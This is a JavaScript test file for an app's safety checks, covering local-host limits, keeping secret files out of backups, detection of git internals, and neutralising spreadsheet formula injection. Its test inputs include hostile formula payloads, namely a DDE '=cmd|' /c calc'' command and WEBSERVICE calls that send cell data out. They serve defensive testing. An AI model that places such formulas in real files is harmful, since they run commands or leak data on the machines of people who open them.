import { test } from 'node:test'; import assert from 'node:assert/strict';
import { localHost, inBackup, runLine, gitInternal, riskyFormula, tameCsv } from '../../src/main/safety.js';
import { toXlsx, makeFile } from '../../src/main/documents.js'; import JSZip from 'jszip';

test('plain http is only for this computer and the home network', () => {
  for (const h of ['localhost', '127.0.0.1', '10.0.0.5', '192.168.1.9', '172.20.0.2', '[::1]']) assert.equal(localHost(h), true, h);
  for (const h of ['localhost.example.com', '10.example.com', '127.example.com', '172.32.0.1', '8.8.8.8']) assert.equal(localHost(h), false, h);
});
test('saved keys and their copies stay out of backups', () => {
  for (const n of ['secrets.json', 'secrets.json.bak', 'secrets.json.tmp', 'secrets.json.damaged-1']) assert.equal(inBackup(n), false, n);
  for (const n of ['settings.json', 'chats/a.json']) assert.equal(inBackup(n), true, n);
});
test('the question before running shows overrides and settings', () => {
  const line = runLine({ command: 'node', args: ['a.js'], env: { A: '1' }, platform_overrides: { win32: { command: 'other', env: { B: '2' } } } }, 'win32');
  assert.match(line, /^other a\.js/); assert.match(line, /A=1/); assert.match(line, /B=2/);
});
test('git internals are recognised', () => {
  for (const p of ['/x/.git/hooks/pre-commit', 'C:\\x\\.GIT\\config', 'C:\\x\\git~1\\config']) assert.equal(gitInternal(p), true, p);
  for (const p of ['/x/.gitignore', '/x/.github/a.yml']) assert.equal(gitInternal(p), false, p);
});
test('formulas that reach out become text, ordinary ones stay', async () => {
  assert.equal(riskyFormula('=SUM(A1:A3)'), false); assert.equal(riskyFormula('=IF(A1="a|b",1,2)'), false);
  for (const f of ['=WEBSERVICE("http://x/"&A1)', '=_xlfn.WEBSERVICE(A1)', "=cmd|' /c calc'!A0"]) assert.equal(riskyFormula(f), true, f);
  const z = await JSZip.loadAsync(await toXlsx([{ rows: [['h'], ['=SUM(1,2)'], ['=HYPERLINK("http://x","y")']] }])); const x = await z.file('xl/worksheets/sheet1.xml').async('string');
  assert.match(x, /<f>SUM\(1,2\)<\/f>/); assert.doesNotMatch(x, /<f>HYPERLINK/);
});
test('csv cells are tamed and program files are refused', async () => {
  assert.equal(tameCsv('a,=SUM(A1),-5\nb,=WEBSERVICE(A1),x'), "a,=SUM(A1),-5\nb,'=WEBSERVICE(A1),x");
  assert.equal(tameCsv('"=HYPERLINK(""http://x"",""y"")",2'), '"\'=HYPERLINK(""http://x"",""y"")",2');
  await assert.rejects(makeFile({ filename: 'a.url', content: 'x' }), /program files/);
});
